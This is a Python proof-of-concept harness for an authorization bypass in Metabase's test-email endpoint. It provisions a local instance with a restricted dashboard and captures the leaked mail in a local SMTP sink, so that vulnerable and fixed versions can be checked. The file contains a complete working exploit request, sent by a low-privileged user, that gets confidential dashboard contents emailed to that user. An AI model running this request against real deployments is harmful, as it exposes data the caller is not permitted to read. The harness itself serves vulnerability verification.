#!/usr/bin/env python3
"""vulnz-921 — Metabase dashboard-subscription authorization bypass.

`POST /api/pulse/test` (the "send a test email" endpoint) accepted a
`dashboard_id` without checking that the caller may read that dashboard.  The
send path renders *every* dashcard of the dashboard, including text cards, so
an authenticated user with no permission on the dashboard could have the
dashboard's contents mailed to an address they control.

This harness provisions a fresh Metabase over its HTTP API, creates the
fixtures, performs the request as the low-privileged user, and captures the
outgoing SMTP mail with a tiny local SMTP sink.  It runs unchanged against the
vulnerable (v0.65.8) and fixed (v0.65.9) images; `--expect` selects the verdict.

Output: one `OBSERVATION <json>` line (machine readable) plus a pretty copy.
Exit code 0 iff the observation matches the expected version behaviour.
"""

import argparse
import email
import json
import re
import socketserver
import sys
import threading
import time
import urllib.error
import urllib.request

DASHBOARD_MARKER = "NIGHTJAR-CONFIDENTIAL-MARKER-7c1d"
TEXT_CARD_SECRET = "ACQUISITION-TARGET-NIGHTJAR-9f42"

MESSAGES = []
SMTP_LOCK = threading.Lock()


class SMTPHandler(socketserver.StreamRequestHandler):
    """Minimal plaintext SMTP sink: accepts one message per DATA block."""

    def handle(self):
        self.wfile.write(b"220 harness ESMTP\r\n")
        self.wfile.flush()
        sender = None
        rcpts = []
        while True:
            line = self.rfile.readline()
            if not line:
                return
            cmd = line.strip()
            up = cmd.upper()
            if up.startswith(b"EHLO"):
                self.wfile.write(b"250-harness\r\n250-8BITMIME\r\n250 SIZE 52428800\r\n")
            elif up.startswith(b"HELO"):
                self.wfile.write(b"250 harness\r\n")
            elif up.startswith(b"MAIL FROM:"):
                sender = cmd[10:].strip().decode("utf-8", "replace")
                self.wfile.write(b"250 OK\r\n")
            elif up.startswith(b"RCPT TO:"):
                rcpts.append(cmd[8:].strip().decode("utf-8", "replace"))
                self.wfile.write(b"250 OK\r\n")
            elif up == b"DATA":
                self.wfile.write(b"354 End data with <CR><LF>.<CR><LF>\r\n")
                self.wfile.flush()
                chunks = []
                while True:
                    data_line = self.rfile.readline()
                    if not data_line:
                        return
                    if data_line in (b".\r\n", b".\n"):
                        break
                    if data_line.startswith(b".."):
                        data_line = data_line[1:]
                    chunks.append(data_line)
                with SMTP_LOCK:
                    MESSAGES.append({"from": sender, "rcpt": rcpts, "raw": b"".join(chunks)})
                self.wfile.write(b"250 OK queued\r\n")
            elif up in (b"RSET", b"NOOP"):
                self.wfile.write(b"250 OK\r\n")
            elif up == b"QUIT":
                self.wfile.write(b"221 Bye\r\n")
                self.wfile.flush()
                return
            else:
                self.wfile.write(b"250 OK\r\n")
            self.wfile.flush()


def start_smtp(port):
    server = socketserver.ThreadingTCPServer(("0.0.0.0", port), SMTPHandler)
    server.daemon_threads = True
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server


def http(method, url, body=None, session=None, timeout=120):
    data = None
    headers = {"Content-Type": "application/json"}
    if body is not None:
        data = json.dumps(body).encode()
    if session:
        headers["X-Metabase-Session"] = session
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            raw = resp.read()
            try:
                return resp.status, json.loads(raw or b"null")
            except Exception:
                return resp.status, raw.decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        raw = exc.read()
        try:
            return exc.code, json.loads(raw or b"null")
        except Exception:
            return exc.code, raw.decode("utf-8", "replace")


def decode_message(raw):
    msg = email.message_from_bytes(raw)
    bodies = []
    if msg.is_multipart():
        for part in msg.walk():
            if part.get_content_maintype() == "multipart":
                continue
            payload = part.get_payload(decode=True)
            if payload:
                bodies.append(payload.decode("utf-8", "replace"))
    else:
        payload = msg.get_payload(decode=True)
        if payload:
            bodies.append(payload.decode("utf-8", "replace"))
    return msg, "\n".join(bodies)


def marker_context(text, marker, span=90):
    idx = text.find(marker)
    if idx < 0:
        return None
    snippet = text[max(0, idx - span): idx + len(marker) + span]
    return re.sub(r"\s+", " ", snippet).strip()


def wait_for_setup(base, timeout=480):
    deadline = time.time() + timeout
    last = None
    while time.time() < deadline:
        try:
            status, props = http("GET", base + "/api/session/properties", timeout=10)
            if status == 200 and isinstance(props, dict):
                last = props
                if props.get("setup-token"):
                    return props
        except Exception as exc:  # server not up yet
            last = str(exc)
        time.sleep(3)
    detail = last.get("has-user-setup") if isinstance(last, dict) else last
    raise RuntimeError("Metabase did not expose a setup token (has-user-setup=%r)" % (detail,))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="http://metabase:3000")
    ap.add_argument("--version", required=True)
    ap.add_argument("--expect", choices=["vulnerable", "fixed"], required=True)
    ap.add_argument("--smtp-port", type=int, default=2525)
    args = ap.parse_args()
    base = args.base.rstrip("/")

    start_smtp(args.smtp_port)
    obs = {"harness": "poc.py", "target_version": args.version,
           "expect": args.expect, "steps": {}}

    props = wait_for_setup(base)
    obs["server_version"] = props.get("version")

    status, body = http("POST", base + "/api/setup", {
        "token": props["setup-token"],
        "user": {"first_name": "Admin", "last_name": "User",
                 "email": "admin@example.com", "password": "AdminPass123!"},
        "prefs": {"site_name": "vulnz-921", "site_locale": "en"},
    })
    obs["steps"]["setup"] = status
    if status != 200:
        raise RuntimeError("setup failed: %s %s" % (status, body))

    status, body = http("POST", base + "/api/session",
                        {"username": "admin@example.com", "password": "AdminPass123!"})
    if status != 200:
        raise RuntimeError("admin login failed: %s %s" % (status, body))
    admin = body["id"]

    # --- fixtures -----------------------------------------------------------
    status, dbs = http("GET", base + "/api/database", session=admin)
    if status != 200:
        raise RuntimeError("database list failed: %s %s" % (status, dbs))
    sample = next((d for d in dbs["data"] if d.get("is_sample")), None)
    if not sample:
        raise RuntimeError("sample database missing: %r" % (dbs,))
    db_id = sample["id"]

    table = None
    deadline = time.time() + 240
    while time.time() < deadline and table is None:
        status, meta = http("GET", base + "/api/database/%d/metadata" % db_id, session=admin)
        if status == 200 and isinstance(meta, dict):
            for candidate in meta.get("tables") or []:
                if candidate.get("name", "").upper() in ("ORDERS", "VENUES"):
                    table = candidate
                    break
        if table is None:
            time.sleep(3)
    if table is None:
        raise RuntimeError("sample table ORDERS/VENUES not synced")
    obs["steps"]["sample_db"] = {"id": db_id, "table": table["name"], "table_id": table["id"]}

    # Low-privileged user: every new user lands in All Users.
    status, body = http("POST", base + "/api/user", {
        "first_name": "Rasta", "last_name": "Toucan", "email": "attacker@example.com",
        "password": "AttackerPass123!"}, session=admin)
    if status not in (200, 201):
        raise RuntimeError("user create failed: %s %s" % (status, body))
    obs["steps"]["attacker_user_id"] = body["id"]

    status, body = http("POST", base + "/api/session",
                        {"username": "attacker@example.com", "password": "AttackerPass123!"})
    if status != 200:
        raise RuntimeError("attacker login failed: %s %s" % (status, body))
    attacker = body["id"]

    # Collection that All Users cannot read.
    status, coll = http("POST", base + "/api/collection",
                        {"name": "Board confidential", "description": "restricted"}, session=admin)
    if status != 200:
        raise RuntimeError("collection create failed: %s %s" % (status, coll))
    coll_id = coll["id"]

    status, groups = http("GET", base + "/api/permissions/group", session=admin)
    if status != 200:
        raise RuntimeError("group list failed: %s %s" % (status, groups))
    all_users = next(g["id"] for g in groups if g["name"] == "All Users")
    status, graph = http("GET", base + "/api/collection/graph", session=admin)
    if status != 200:
        raise RuntimeError("collection graph failed: %s %s" % (status, graph))
    group_graph = graph["groups"][str(all_users)]
    group_graph[str(coll_id)] = "none"
    status, body = http("PUT", base + "/api/collection/graph?force=true",
                        {"groups": {str(all_users): group_graph}}, session=admin)
    if status != 200:
        raise RuntimeError("collection graph update failed: %s %s" % (status, body))
    obs["steps"]["collection_perm_revoke"] = status

    # A card the low-privileged user *can* read: it only exists so the request
    # passes the endpoint's per-card read checks.
    status, card = http("POST", base + "/api/card", {
        "name": "Public order count",
        "display": "table",
        "dataset_query": {"database": db_id, "type": "query",
                          "query": {"source-table": table["id"], "aggregation": [["count"]]}},
        "visualization_settings": {},
        "collection_id": None,
        "parameters": [],
    }, session=admin)
    if status != 200:
        raise RuntimeError("card create failed: %s %s" % (status, card))
    card_id = card["id"]

    # Confidential dashboard: a text card holds the secret, because the send
    # path renders virtual dashcards without any per-card permission check.
    status, dash = http("POST", base + "/api/dashboard", {
        "name": "CONFIDENTIAL " + DASHBOARD_MARKER,
        "description": "Board-only dashboard",
        "collection_id": coll_id,
        "parameters": [],
    }, session=admin)
    if status != 200:
        raise RuntimeError("dashboard create failed: %s %s" % (status, dash))
    dash_id = dash["id"]
    status, body = http("PUT", base + "/api/dashboard/%d" % dash_id, {
        "dashcards": [{
            "id": -1, "card_id": None, "row": 0, "col": 0, "size_x": 10, "size_y": 4,
            "visualization_settings": {
                "virtual_card": {"display": "text", "name": None, "dataset_query": {}},
                "text": "%s — do not share outside the board" % TEXT_CARD_SECRET,
            },
        }],
    }, session=admin)
    if status != 200:
        raise RuntimeError("dashcard create failed: %s %s" % (status, body))
    obs["steps"]["dashcard_update"] = status

    # --- controls -----------------------------------------------------------
    status, _ = http("GET", base + "/api/dashboard/%d" % dash_id, session=attacker)
    obs["steps"]["attacker_get_dashboard"] = status
    status, _ = http("GET", base + "/api/card/%d" % card_id, session=attacker)
    obs["steps"]["attacker_get_card"] = status

    # --- trigger ------------------------------------------------------------
    with SMTP_LOCK:
        MESSAGES.clear()
    payload = {
        "name": "preview",
        "dashboard_id": dash_id,
        "cards": [{"id": card_id, "include_csv": False, "include_xls": False,
                   "dashboard_card_id": None}],
        "channels": [{"enabled": True, "channel_type": "email", "schedule_type": "daily",
                      "schedule_hour": 12, "schedule_day": None,
                      "recipients": [{"email": "attacker@example.com"}]}],
        "skip_if_empty": False,
        "parameters": [],
    }
    status, body = http("POST", base + "/api/pulse/test", payload, session=attacker, timeout=300)
    obs["steps"]["pulse_test"] = status
    obs["steps"]["pulse_test_body"] = body

    # --- captured mail ------------------------------------------------------
    deadline = time.time() + (45 if args.expect == "vulnerable" else 12)
    subject = None
    recipient = None
    title_ctx = None
    secret_ctx = None
    while time.time() < deadline:
        with SMTP_LOCK:
            msgs = list(MESSAGES)
        for message in msgs:
            msg, text = decode_message(message["raw"])
            haystack = (msg.get("Subject") or "") + "\n" + text
            if DASHBOARD_MARKER in haystack:
                subject = msg.get("Subject")
                recipient = ", ".join(message["rcpt"])
                title_ctx = marker_context(haystack, DASHBOARD_MARKER)
                secret_ctx = marker_context(haystack, TEXT_CARD_SECRET)
                break
        if title_ctx:
            break
        time.sleep(2)

    obs["email_count"] = len(MESSAGES)
    obs["email_sent"] = bool(MESSAGES)
    obs["email_subject"] = subject
    obs["email_recipient"] = recipient
    obs["email_has_dashboard_title"] = title_ctx is not None
    obs["email_has_text_card_secret"] = secret_ctx is not None
    obs["email_dashboard_title_context"] = title_ctx
    obs["email_text_card_context"] = secret_ctx

    if args.expect == "vulnerable":
        ok = (status == 200
              and obs["steps"]["attacker_get_dashboard"] == 403
              and obs["steps"]["attacker_get_card"] == 200
              and obs["email_sent"]
              and obs["email_has_dashboard_title"]
              and obs["email_has_text_card_secret"])
    else:
        ok = (status == 403
              and obs["steps"]["attacker_get_dashboard"] == 403
              and obs["steps"]["attacker_get_card"] == 200
              and not obs["email_has_text_card_secret"]
              and not obs["email_has_dashboard_title"])
    obs["ok"] = ok

    print("OBSERVATION " + json.dumps(obs, sort_keys=True, separators=(",", ":")))
    print(json.dumps(obs, indent=2, sort_keys=True))
    return 0 if ok else 1


if __name__ == "__main__":
    try:
        sys.exit(main())
    except Exception as exc:  # keep the failure machine readable
        print("OBSERVATION " + json.dumps({"ok": False, "error": repr(exc)}, sort_keys=True))
        print("ERROR %r" % (exc,), file=sys.stderr)
        sys.exit(2)
